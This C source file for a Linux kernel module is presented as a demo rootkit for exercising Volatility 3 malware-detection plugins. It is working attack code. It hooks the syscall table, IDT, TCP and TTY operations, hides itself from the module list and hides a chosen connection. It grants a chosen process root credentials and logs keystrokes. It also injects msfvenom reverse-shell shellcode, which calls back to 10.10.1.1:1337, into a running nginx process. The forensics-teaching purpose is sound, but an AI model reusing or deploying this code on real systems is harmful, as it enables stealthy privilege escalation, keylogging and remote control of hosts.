/*
Example kernel module that does all the things that vol3 plugins look for in the linux.malware.* section. 
Built this because some of the more niche plugins are hard to see the value in without an example. 

Shoutout to these amazing guides: https://sysprog21.github.io/lkmpg/
                                  https://xcellerator.github.io/posts/linux_rootkits_02/

Plugins you can verify/experiment with using this tool:
    linux.malware.check_idt.Check_idt
                        Checks if the IDT has been altered
    linux.malware.check_modules.Check_modules
                        Compares module list to sysfs info, if available
    linux.malware.check_syscall.Check_syscall
                        Check system call table for hooks - not more modern kprobes based hooks will evade this detection!
    linux.malware.hidden_modules.Hidden_modules
                        Carves memory to find hidden kernel modules
    linux.malware.keyboard_notifiers.Keyboard_notifiers
                        Parses the keyboard notifier call chain
    linux.malware.malfind.Malfind
                        Lists process memory ranges that potentially contain injected code by looking for RWX regions
    linux.malware.modxview.Modxview
                        Centralize lsmod, check_modules and hidden_modules
    linux.malware.netfilter.Netfilter
                        Lists Netfilter hooks.
    linux.malware.tty_check.Tty_Check
                        Checks tty devices for hooks.

For educational purposes only of course!
- Logan 
*/


#include <linux/init.h>
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/list.h>
#include <linux/printk.h> 
#include <linux/pid.h>
#include <linux/sched.h>
#include <linux/cred.h>
#include <linux/keyboard.h>
#include <linux/fs.h>
#include <net/tcp.h>
#include <linux/kprobes.h>
#include <linux/inet.h>
#include <linux/dirent.h>
#include <asm/unistd.h>
#include <asm/desc.h>
#include <linux/mm.h>
#include <linux/sched/mm.h>
#include <asm/idtentry.h>
#include <linux/mman.h>
#include <linux/netfilter.h>
#include <linux/netfilter_ipv4.h>
#include <linux/ip.h>
#include <linux/tty.h>
#include <linux/tty_ldisc.h>


MODULE_LICENSE("GPL");
MODULE_AUTHOR("Logan");
MODULE_DESCRIPTION("A simple module to test vol3 linux.malware.* plugins");
MODULE_VERSION("1.337");


//  shellcode to inject into a target process that will show up in malfind
//  generated using: msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.1.1 LPORT=1337 -f c 
unsigned char SHELLCODE[]  = 
"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05\x48\x97"
"\x48\xb9\x02\x00\x05\x39\x0a\x0a\x01\x01\x51\x48\x89\xe6"
"\x6a\x10\x5a\x6a\x2a\x58\x0f\x05\x6a\x03\x5e\x48\xff\xce"
"\x6a\x21\x58\x0f\x05\x75\xf6\x6a\x3b\x58\x99\x48\xbb\x2f"
"\x62\x69\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48"
"\x89\xe6\x0f\x05";


// target process to inject the shellcode into 
static char MALFIND_TARGET[] = "nginx";


// switches to toggle which plugins to demo 
static bool afinfo = false;
static bool hook_syscall = false;
static bool hide_module = false;
static bool escalate_creds = false;
static bool hook_idt = false;
static bool hide_process = false; 
static bool keyboard_notifier = false; 
static bool malfind = false; 
static bool netfilter = false; 
static bool tty = false; 

module_param(afinfo, bool, 0000);
MODULE_PARM_DESC(afinfo, "linux.malware.check_afinfo");

module_param(hook_syscall, bool, 0000); 
MODULE_PARM_DESC(hook_syscall, "linux.malware.check_syscall"); 

module_param(hide_module, bool, 0000); 
MODULE_PARM_DESC(hide_module, "linux.malware.hidden_modules");

module_param(escalate_creds, bool, 0000);  
MODULE_PARM_DESC(escalate_creds, "linux.malware.check_creds");

module_param(hook_idt, bool, 0000);  
MODULE_PARM_DESC(hook_idt, "linux.malware.check_idt");

module_param(hide_process, bool, 0000);  
MODULE_PARM_DESC(hide_process, "linux.psscan");


module_param(keyboard_notifier, bool, 0000);  
MODULE_PARM_DESC(keyboard_notifier, "linux.malware.keyboard_notifiers");

module_param(malfind, bool, 0000);  
MODULE_PARM_DESC(malfind, "linux.malware.malfind");

module_param(netfilter, bool, 0000);  
MODULE_PARM_DESC(netfilter, "linux.malware.netfilter");

module_param(tty, bool, 0000);  
MODULE_PARM_DESC(tty, "linux.malware.tty_check");


// for escalate_creds and hide_process
static int target_pid = 0; 
module_param(target_pid, int, S_IRUSR | S_IWUSR | S_IRGRP | S_IROTH);
MODULE_PARM_DESC(target_pid, "Target process PID for hide_process and/or escalate_creds");

// IP to hide from /proc/net/tcp
static char *filter_ip = "0.0.0.0";
module_param(filter_ip, charp, 0000);
MODULE_PARM_DESC(filter_ip, "IP to hide from /proc/net/tcp");


// cr0 enables and disables write protection, turn it off/on with these functions 
static void disable_wp(void) {
    unsigned long cr0;
    asm volatile("mov %%cr0, %0" : "=r"(cr0));
    cr0 &= ~(1UL << 16); // clear the 16th bit
    asm volatile("mov %0, %%cr0" :: "r"(cr0));
}

static void enable_wp(void) {
    unsigned long cr0;
    asm volatile("mov %%cr0, %0" : "=r"(cr0));
    cr0 |= (1UL << 16);
    asm volatile("mov %0, %%cr0" :: "r"(cr0));
}


// kallsyms_lookup_name no longer exported so we gotta use kprobe to make our own version
static struct kprobe kp = {
    .symbol_name = "kallsyms_lookup_name"
};

typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
static kallsyms_lookup_name_t my_kallsyms_lookup_name = NULL;

static int resolve_kallsyms(void) {
    int ret = register_kprobe(&kp);
    if (ret < 0) {
        pr_err("demo: kprobe registration failed: %d\n", ret);
        return ret;
    }

    my_kallsyms_lookup_name = (kallsyms_lookup_name_t) kp.addr;
    unregister_kprobe(&kp);
    return 0;
}


struct task_struct *find_process_by_name(const char *name) {
    // helper function to get the task_struct given a process name
    struct task_struct *task;
    rcu_read_lock();
    for_each_process(task) {
        if (strncmp(task->comm, name, TASK_COMM_LEN) == 0) {
            rcu_read_unlock();  
            return task;
        }
    }
    rcu_read_unlock();
    return NULL;
}

static int (*orig_tcp_show)(struct seq_file *seq, void*v) = NULL;

static int hooked_tcp_show(struct seq_file *seq, void *v) {
   // filter out the target IP address to hide a network connection 
   if (v != SEQ_START_TOKEN) {
        struct sock *sk = v;
        struct inet_sock *inet = inet_sk(sk);
        __be32 target; 
        const char *end;
        in4_pton(filter_ip, -1, (u8*)&target, -1, &end);
        pr_info("demo: hooked_tcp_show saddr=%pI4 daddr=%pI4 target=%pI4\n",
            &inet->inet_saddr, &inet->inet_daddr, &target);
        if (inet->inet_saddr == target || inet->inet_daddr == target) {
            pr_info("demo: filtering out connection\n");
            return 0;
        }
   }
    return orig_tcp_show(seq, v);
}


static void do_afinfo(void) {
    pr_info("demo: afinfo\n");

    struct seq_operations *seq_ops = (struct seq_operations *) my_kallsyms_lookup_name("tcp4_seq_ops");
    if (!seq_ops) {
        pr_err("demo: couldn't find tcp4_seq_ops\n");
        return;
    }
    pr_info("demo: afinfo got seq_ops\n");

    // need to change the memory protections of seq_ops to modify this
    preempt_disable();
    disable_wp();
    orig_tcp_show = seq_ops->show;
    seq_ops->show = hooked_tcp_show; // replace the tcp show ops with our own
    enable_wp();
    preempt_enable();
    pr_info("demo: afinfo done\n");
    pr_info("demo: will hide IP address: %s\n", filter_ip);
}

static void undo_afinfo(void) {
    struct seq_operations *seq_ops = (struct seq_operations *)my_kallsyms_lookup_name("tcp4_seq_ops");
    if (seq_ops && orig_tcp_show) {
        preempt_disable();
        disable_wp();
        seq_ops->show = orig_tcp_show; // replace with the real one on close
        enable_wp();
        preempt_enable();
    }
}

// hook sys_open and sys_read, this can easily be extended to hook any syscall number
static unsigned long *syscall_table = NULL;
static asmlinkage long (*orig_open)(const struct pt_regs *regs);
static asmlinkage long (*orig_read)(const struct pt_regs *regs);


static asmlinkage long hooked_open(const struct pt_regs *regs) {
    // Simply return, shows up as hooked
    long ret = orig_open(regs); // call the original to get the return value 
    return ret;
}


int contains_str(const char *buf, const char *target) {
    if (!*target) return 1; 
    int i; 
    for (i = 0; buf[i] != '\0'; i++) {
        int j = 0;
        // Compare needle with substring of haystack starting at i
        while (target[j] != '\0' && buf[i + j] == target[j]) {
            j++;
        }
        // If we reached the end of needle, it means it's found
        if (target[j] == '\0') {
            return 1; // Found
        }
    }
    return 0; // Not found
}



static asmlinkage long hooked_read(const struct pt_regs *regs) {
    // same as sys_open, just call the original, but this is where you could filter things out or other cool stuff
    int ret = orig_read(regs);
    return ret; 
}




static void do_hook_syscall(void) {
    pr_info("demo: syscalls..\n");
    syscall_table = (unsigned long *) my_kallsyms_lookup_name("sys_call_table");
    if (!syscall_table) {
        pr_err("demo: can't find sys_call_table symbol\n");
        return;
    }
    pr_info("demo: hook_syscall sys_call_table at %px\n", syscall_table);
    orig_open = (void *)syscall_table[__NR_open];
    orig_read = (void *)syscall_table[__NR_read];

    preempt_disable();
    disable_wp();
    syscall_table[__NR_open] = (unsigned long)hooked_open;
    syscall_table[__NR_read] = (unsigned long) hooked_read; 
    enable_wp();
    preempt_enable();
    flush_cache_all(); // flush the TLB to force a reload
    pr_info("demo: syscalls hooked\n");
    // verify 
    pr_info("demo: table entry is now: %lx\n", syscall_table[__NR_open]);
    pr_info("demo: hook function is at: %lx\n", (unsigned long)hooked_open);
    pr_info("demo: original open is at: %lx\n", (unsigned long)orig_open);
}


static void undo_hook_syscall(void) {
    if (!syscall_table) return;
    // overwrite the syscall table with the original function pointers 
    preempt_disable();
    disable_wp();
    syscall_table[__NR_open] = (unsigned long)orig_open;
    syscall_table[__NR_read] = (unsigned long)orig_read;
    enable_wp();
    preempt_enable();
    flush_cache_all();
}

static gate_desc orig_idt_entry;
static void (*orig_int0_fn)(void) = NULL;

static void hooked_int0(void) {
    // could make this much more evil, for now just log that it happened.
    // int 0x0 is triggered when a divide-by-0 occurs, this can lay dormat as a trigger and then be intentionally tripped later.  
    pr_info("demo: interupt triggered!\n");
    orig_int0_fn();
}

static gate_desc *saved_idt = NULL;

static void do_hook_idt(void) {
    // TODO - this still doesn't actually hook but should show up in vol3 
    pr_info("demo: hook_idt\n");
    saved_idt = (gate_desc *)my_kallsyms_lookup_name("idt_table");
    if (!saved_idt) {
        pr_err("demo: couldn't find idt_table\n");
        return;
    }
    pr_info("demo: idt_table at %px\n", saved_idt);

    // extract original handler address from descriptor before replacing
    orig_int0_fn = (void (*)(void))gate_offset(&saved_idt[0x00]);
    pr_info("demo: original handler at %px\n", orig_int0_fn);

    // save full descriptor for restore
    memcpy(&orig_idt_entry, &saved_idt[0x00], sizeof(gate_desc));

    gate_desc new_desc;
    memset(&new_desc, 0, sizeof(new_desc));
    pack_gate(&new_desc, GATE_INTERRUPT, (unsigned long)hooked_int0, 0, 0, __KERNEL_CS);

    preempt_disable();
    disable_wp();
    memcpy(&saved_idt[0x00], &new_desc, sizeof(gate_desc));
    enable_wp();
    preempt_enable();
    // make sure it all worked as expected 
    unsigned long written = gate_offset(&saved_idt[0x00]);
    pr_info("demo: idt entry is now %px, expected %px\n", (void *)written, hooked_int0);
    pr_info("demo: hook_idt - idt hooked\n");
}


static void undo_hook_idt(void) {
    if (!saved_idt || !orig_int0_fn) return;
    preempt_disable();
    disable_wp();
    memcpy(&saved_idt[0x00], &orig_idt_entry, sizeof(gate_desc));
    enable_wp();
    preempt_enable();
}

static struct work_struct malfind_work;

static void malfind_worker(struct work_struct *work) {
    // writes shellcode into the target process, shows up in malfind
    struct task_struct *target = find_process_by_name(MALFIND_TARGET);
    if (!target) {
        pr_err("demo: no target process found\n");
        return;
    }
    pr_info("demo: found target pid %d\n", target->pid);

    struct mm_struct *mm = get_task_mm(target);
    if (!mm) {
        pr_err("demo: can't get mm for target\n");
        return;
    }

    kthread_use_mm(mm);

    unsigned long addr = vm_mmap(NULL, 0, PAGE_SIZE,
        PROT_READ | PROT_WRITE | PROT_EXEC,
        MAP_ANONYMOUS | MAP_PRIVATE, 0);

    if (IS_ERR_VALUE(addr)) {
        pr_err("demo: vm_mmap failed\n");
        kthread_unuse_mm(mm);
        mmput(mm);
        return;
    }

    pr_info("demo: allocated RWX page at %lx in target\n", addr);

    if (copy_to_user((void __user *)addr, SHELLCODE, sizeof(SHELLCODE)))
        pr_err("demo: copy_to_user failed\n");

    kthread_unuse_mm(mm);
    mmput(mm);
}

static void do_malfind(void) {
    pr_info("demo: malfind\n");
    INIT_WORK(&malfind_work, malfind_worker); // need to use a kernel thread to switch to another process's mm
    schedule_work(&malfind_work);
}



static unsigned int my_nf_hookfn(void *priv, struct sk_buff *skb,
                                  const struct nf_hook_state *state) {
    // In a real rootkit using a netfilter, this is where a magic packet based backdoor or other neat stuff would be, here we just return. Still shows up in vol3. 
    return NF_ACCEPT;
}

static struct nf_hook_ops my_nf_hook_pre = {
    .hook     = my_nf_hookfn,
    .pf       = PF_INET,
    .hooknum  = NF_INET_PRE_ROUTING, // can also do POST_ROUTING but PRE_ROUTING is where all the fun is
    .priority = NF_IP_PRI_FIRST,
};



static void do_netfilter(void) {
    // register both pre routing net filter 
    pr_info("demo: netfilter\n");
    int ret = nf_register_net_hook(&init_net, &my_nf_hook_pre); 
    if (ret < 0) {
        pr_err("demo: nf_register_net_hook failed\n");
    }
    else {
        pr_info("demo: netfilter hook registered\n");
    }
}


static void undo_netfilter(void) {
    nf_unregister_net_hook(&init_net, &my_nf_hook_pre);
    pr_info("demo: netfilter hook removed\n");
}


static void (*orig_receive_buf)(struct tty_struct *tty, const unsigned char *cp,const char *fp, int count) = NULL;

static void hooked_receive_buf(struct tty_struct *tty, const unsigned char *cp,const char *fp, int count) {
    pr_info("demo: tty receive_buf hooked!\n");
    orig_receive_buf(tty, cp, fp, count);
}

static struct tty_ldisc_ops *n_tty_ops = NULL;

static void do_tty(void) {
    pr_info("demo: tty\n");
    n_tty_ops = (struct tty_ldisc_ops *)my_kallsyms_lookup_name("n_tty_ops");
    if (!n_tty_ops) {
        pr_err("demo: couldn't find n_tty_ops\n"); 
        return;
    }
    pr_info("demo: n_tty_ops at %px\n", n_tty_ops);
    pr_info("demo: original receive_buf at %px\n", n_tty_ops->receive_buf);
    orig_receive_buf = n_tty_ops->receive_buf;
    preempt_disable();
    disable_wp();
    n_tty_ops->receive_buf = hooked_receive_buf;
    enable_wp();
    preempt_enable();
    pr_info("demo: tty receive_buf hooked\n");
}

static void undo_tty(void) {
    if (!n_tty_ops || !orig_receive_buf) return;
    preempt_disable();
    disable_wp();
    n_tty_ops->receive_buf = orig_receive_buf;
    enable_wp();
    preempt_enable();
    pr_info("demo: tty receive_buf restored\n");
}
  

static void do_escalate_creds(void) {
    // share creds with kthreadd which will always be root
    pr_info("demo: escalate_creds\n");
    pr_info("demo: target process pid: %d\n", target_pid);
    struct task_struct *task;

    struct pid *pid = find_get_pid(target_pid);
    if (!pid) {
        pr_err("demo: pid %d not found\n", target_pid);
        return;
    }
    task = pid_task(pid, PIDTYPE_PID);
    put_pid(pid);
    if (!task) {
        pr_err("demo: no task for pid %d\n", target_pid);
        return;
    }
    // could also pick pid 1 - systemd or any other process known to be running as root
    struct task_struct *init = pid_task(find_get_pid(2), PIDTYPE_PID);
    if (!init) {
        pr_err("demo: escalate_creds failed, can't find PID 2\n");
        return;
    }
    task_lock(task);
    task->cred = init->cred; // target task and kthreadd (root) share creds 
    task_unlock(task);  // target task is now running as root, neat!
    pr_info("demo: process %d is now root\n", target_pid); 

}

static int keystroke_press(struct notifier_block *nb, unsigned long action, void *data) {
    struct keyboard_notifier_param *param = data;
    // turns out decoding these keystrokes is more difficult than it would seem. For now, just log to dmesg. 
    if (action == KBD_KEYCODE && param->down) {
        pr_info("demo: keypress: %d\n", param->value);
    }
    return NOTIFY_OK; 
}


static struct notifier_block keystroke_nb = {
    .notifier_call = keystroke_press,
};


static void do_keyboard_notifier(void) {
    pr_info("demo: keyboard_notifier\n");
    register_keyboard_notifier(&keystroke_nb);

}


static void undo_keyboard_notifier(void) {
    unregister_keyboard_notifier(&keystroke_nb);
}


static void do_hide_module(void) {
    // hidden modules - removes self from linked list of modules so lsmod can't find us anymore
    // isn't it crazy that this is all it takes to become a hidden module? 
    pr_info("demo: hide_module\n");
    static struct list_head *prev_module;
    prev_module = THIS_MODULE->list.prev;
    // remove ourselves from the linked list
    list_del(&THIS_MODULE->list); 
    pr_info("demo: unlinked :)\n");
    /*
    FOR TESTING UNCOMMENT THE FOLLOWING LINE TO ADD THE MODULE BACK IN
    Otherwise you won't be able to remove it because lsmod/rmmod won't know what you're talking about. 
    */
    //list_add(&THIS_MODULE->list, prev_module);

}

// Entry when module is inserted 
static int __init mod_init(void) {
    pr_info("------\ndemo: rootkit loaded :)\n------\n");
    if (resolve_kallsyms() < 0) {
        pr_err("demo: failed to resolve kallsyms\n");
        return -1;
    }
    if (afinfo) do_afinfo();
    if (hook_syscall) do_hook_syscall();
    if (hide_module) do_hide_module();
    if (escalate_creds) do_escalate_creds();
    if (hook_idt) do_hook_idt();
    if (keyboard_notifier) do_keyboard_notifier();
    if (malfind) do_malfind();
    if (netfilter) do_netfilter();
    if (tty) do_tty();

    return 0;
}


// cleanup function called when rmmod invoked 
static void __exit mod_exit(void) {
    pr_info("demo: Goodbye world :(\n");
    if (keyboard_notifier) undo_keyboard_notifier();
    if (afinfo) undo_afinfo();
    if (hook_syscall) undo_hook_syscall();
    if (netfilter) undo_netfilter();
    if (tty) undo_tty();
    if (hook_idt) undo_hook_idt();
}




module_init(mod_init);
module_exit(mod_exit);

